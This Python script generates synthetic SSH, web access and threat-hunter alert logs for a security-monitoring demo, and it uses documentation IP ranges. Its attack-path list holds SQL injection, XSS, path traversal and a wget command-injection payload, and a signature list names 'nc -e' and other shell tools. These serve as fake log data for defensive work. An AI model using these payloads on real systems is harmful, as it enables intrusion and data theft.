"""Generate realistic but fully synthetic auth.log, access.log and threat-hunter alerts.json for the demo.

All IPs come from the RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24,
203.0.113.0/24), so no real host is ever named as an attacker. Countries are assigned
at random and written to ip_country.csv for the map view.

Usage: python scripts/generate_sample_logs.py [--days 7] [--seed 42] [--out data/sample]
"""

from __future__ import annotations

import argparse
import csv
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

COUNTRIES = [
    ("CHN", "China", 18), ("RUS", "Russia", 14), ("USA", "United States", 12), ("BRA", "Brazil", 7),
    ("VNM", "Vietnam", 7), ("IND", "India", 6), ("NLD", "Netherlands", 6), ("DEU", "Germany", 5),
    ("KOR", "South Korea", 5), ("IRN", "Iran", 4), ("UKR", "Ukraine", 3), ("IDN", "Indonesia", 3),
    ("TUR", "Turkey", 3), ("FRA", "France", 3), ("SGP", "Singapore", 2), ("ROU", "Romania", 2),
]

USERNAMES = ["root", "admin", "ubuntu", "test", "user", "oracle", "postgres", "git", "pi", "ftp",
             "guest", "deploy", "mysql", "support", "jenkins", "hadoop", "ec2-user", "minecraft"]

NORMAL_PATHS = ["/", "/index.html", "/about", "/blog", "/blog/post-1", "/blog/post-2", "/contact",
                "/static/css/main.css", "/static/js/app.js", "/images/logo.png", "/favicon.ico",
                "/api/v1/status", "/api/v1/products", "/login", "/robots.txt", "/sitemap.xml"]

ATTACK_PATHS = [
    "/.env", "/.git/config", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/admin",
    "/etc/passwd", "/../../../../etc/passwd", "/index.php?id=1'%20OR%20'1'='1",
    "/search?q=<script>alert(1)</script>", "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users",
    "/backup.sql", "/config.php.bak", "/cgi-bin/luci", "/shell.php", "/manager/html",
    "/index.php?cmd=wget%20http://example.invalid/x.sh", "/api/v1/users?id=sleep(5)",
]

NORMAL_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
]
SCANNER_UA = ["sqlmap/1.8#stable (https://sqlmap.org)", "Mozilla/5.00 (Nikto/2.5.0)", "python-requests/2.32.3",
              "Mozilla/5.0 zgrab/0.x", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
              "gobuster/3.6", "curl/8.5.0"]


def doc_ips() -> list[str]:
    ips = []
    for prefix in ("192.0.2", "198.51.100", "203.0.113"):
        ips += [f"{prefix}.{i}" for i in range(1, 255)]
    return ips


def syslog_ts(t: datetime) -> str:
    return f"{t:%b} {t.day:>2} {t:%H:%M:%S}"


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--days", type=int, default=7)
    ap.add_argument("--seed", type=int, default=42)
    ap.add_argument("--out", type=Path, default=Path(__file__).resolve().parent.parent / "data" / "sample")
    args = ap.parse_args()

    rng = random.Random(args.seed)
    args.out.mkdir(parents=True, exist_ok=True)
    end = datetime(2026, 12, 14, 23, 59, 59, tzinfo=timezone.utc)
    start = end - timedelta(days=args.days)
    span = (end - start).total_seconds()

    admin_ip = "198.51.100.10"
    pool = [ip for ip in doc_ips() if ip != admin_ip]  # the legit admin never appears as an attacker
    rng.shuffle(pool)
    weights = [w for _, _, w in COUNTRIES]
    country_of = {ip: rng.choices(COUNTRIES, weights)[0][:2] for ip in pool}

    brute_ips = pool[:25]
    scanner_ips = pool[25:45]
    normal_ips = pool[45:200]
    country_of[admin_ip] = ("TUR", "Turkey")

    auth, access = [], []

    def rand_time(hour_bias: bool = False) -> datetime:
        t = start + timedelta(seconds=rng.uniform(0, span))
        if hour_bias and rng.random() < 0.6:  # attacks cluster at night (UTC)
            t = t.replace(hour=rng.choice([0, 1, 2, 3, 4, 22, 23]))
        return t

    # Legitimate admin logins
    for _ in range(args.days * 3):
        t = rand_time()
        auth.append((t, f"{syslog_ts(t)} web01 sshd[{rng.randint(1000, 65000)}]: Accepted publickey for deploy "
                        f"from {admin_ip} port {rng.randint(40000, 65000)} ssh2"))

    # SSH brute force bursts
    for ip in brute_ips:
        for _ in range(rng.randint(1, 4)):
            t = rand_time(hour_bias=True)
            for _ in range(rng.randint(8, 120)):
                t += timedelta(seconds=rng.uniform(0.5, 6))
                user = rng.choice(USERNAMES)
                pid = rng.randint(1000, 65000)
                port = rng.randint(30000, 65000)
                if user != "root" and rng.random() < 0.4:
                    auth.append((t, f"{syslog_ts(t)} web01 sshd[{pid}]: Invalid user {user} from {ip} port {port}"))
                    auth.append((t, f"{syslog_ts(t)} web01 sshd[{pid}]: Failed password for invalid user {user} "
                                    f"from {ip} port {port} ssh2"))
                else:
                    auth.append((t, f"{syslog_ts(t)} web01 sshd[{pid}]: Failed password for {user} from {ip} "
                                    f"port {port} ssh2"))

    # One compromised account: brute force followed by success
    t = rand_time(hour_bias=True)
    bad = brute_ips[0]
    for _ in range(60):
        t += timedelta(seconds=rng.uniform(1, 4))
        auth.append((t, f"{syslog_ts(t)} web01 sshd[{rng.randint(1000, 65000)}]: Failed password for test from {bad} "
                        f"port {rng.randint(30000, 65000)} ssh2"))
    t += timedelta(seconds=3)
    auth.append((t, f"{syslog_ts(t)} web01 sshd[{rng.randint(1000, 65000)}]: Accepted password for test from {bad} "
                    f"port {rng.randint(30000, 65000)} ssh2"))

    # Noise lines that the parser must skip
    for _ in range(200):
        t = rand_time()
        auth.append((t, f"{syslog_ts(t)} web01 CRON[{rng.randint(1000, 65000)}]: pam_unix(cron:session): session "
                        f"opened for user root(uid=0) by (uid=0)"))

    def access_line(t: datetime, ip: str, method: str, path: str, status: int, ua: str) -> str:
        size = rng.randint(150, 48000) if status == 200 else rng.randint(150, 600)
        return (f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S %z}] "{method} {path} HTTP/1.1" {status} {size} '
                f'"-" "{ua}"')

    # Normal web traffic with a daytime peak
    for _ in range(args.days * 900):
        t = rand_time()
        if rng.random() < 0.5:
            t = t.replace(hour=rng.choice(range(8, 22)))
        path = rng.choice(NORMAL_PATHS)
        status = rng.choices([200, 304, 404, 500], [85, 10, 4, 1])[0]
        method = "POST" if path == "/login" and rng.random() < 0.3 else "GET"
        access.append((t, access_line(t, rng.choice(normal_ips), method, path, status, rng.choice(NORMAL_UA))))

    # Scanners
    for ip in scanner_ips:
        ua = rng.choice(SCANNER_UA + NORMAL_UA)
        t = rand_time(hour_bias=True)
        for _ in range(rng.randint(15, 160)):
            t += timedelta(seconds=rng.uniform(0.1, 2))
            if rng.random() < 0.55:
                path, status = rng.choice(ATTACK_PATHS), rng.choice([404, 404, 403, 400])
            else:
                path, status = f"/{rng.choice(['old', 'test', 'dev', 'backup', 'tmp', 'api'])}{rng.randint(1, 99)}", 404
            access.append((t, access_line(t, ip, "GET", path, status, ua)))

    # A malformed line the parser must skip
    access.append((end, "this is not a valid access log line"))

    # threat-hunter alerts.json (same format hunter.py writes, Turkish labels).
    # Part of the attackers also appear in auth/access logs so cross-source correlation has data.
    import json

    net_ips = brute_ips[:8] + scanner_ips[:8] + pool[200:220]
    lan_ips = [f"192.168.1.{i}" for i in (23, 57, 104)]
    signatures = ["/bin/bash", "wget http", "cmd.exe", "/etc/passwd", "powershell", "base64 -d", "nc -e"]
    alerts = []

    def alert(t: datetime, ip: str, label: str, details: str) -> None:
        alerts.append((t, json.dumps({"timestamp": f"{t:%Y-%m-%d %H:%M:%S}", "src_ip": ip, "type": label,
                                      "details": details}, ensure_ascii=False)))

    for ip in net_ips:
        t = rand_time(hour_bias=True)
        kinds = rng.sample(["syn", "port", "dpi", "http"], k=rng.randint(1, 3))
        for _ in range(rng.randint(2, 25)):
            t += timedelta(seconds=rng.uniform(10, 120))  # hunter rate-limits one alert per IP+type per 10 s
            k = rng.choice(kinds)
            if k == "syn":
                alert(t, ip, "SYN Flood (DoS)", f"{rng.randint(51, 900)} SYN/10sn")
            elif k == "port":
                alert(t, ip, "Port Tarama", f"{rng.randint(16, 1024)} farkli port")
            elif k == "dpi":
                alert(t, ip, "Zararli Payload", f"Imza: {rng.choice(signatures)}")
            else:
                alert(t, ip, "HTTP Brute Force", f"{rng.randint(51, 400)} HTTP istek/10sn port:{rng.choice([80, 443])}")
        if rng.random() < 0.5:
            alert(t + timedelta(seconds=1), ip, "IPS_BAN", "Firewall rule added")

    for ip in lan_ips:  # inside threats
        t = rand_time()
        alert(t, ip, "ARP Sahteciligi (MITM)", "MAC: a4:5e:60:11:22:33 --> 00:0c:29:ab:cd:ef")
        for _ in range(rng.randint(1, 6)):
            t += timedelta(minutes=rng.uniform(1, 30))
            alert(t, ip, "DNS Tuneli", f"Kucuk: {rng.randbytes(20).hex()}.exfil.example.invalid...")
        country_of.pop(ip, None)

    alerts.append((end, "{not valid json"))
    alerts.sort(key=lambda x: x[0])
    (args.out / "alerts.json").write_text("\n".join(line for _, line in alerts) + "\n", encoding="utf-8")

    auth.sort(key=lambda x: x[0])
    access.sort(key=lambda x: x[0])
    (args.out / "auth.log").write_text("\n".join(line for _, line in auth) + "\n", encoding="utf-8")
    (args.out / "access.log").write_text("\n".join(line for _, line in access) + "\n", encoding="utf-8")
    with (args.out / "ip_country.csv").open("w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        w.writerow(["ip", "iso3", "country"])
        for ip, (iso3, name) in sorted(country_of.items()):
            w.writerow([ip, iso3, name])

    print(f"auth.log: {len(auth)}, access.log: {len(access)}, alerts.json: {len(alerts)} lines -> {args.out}")


if __name__ == "__main__":
    main()
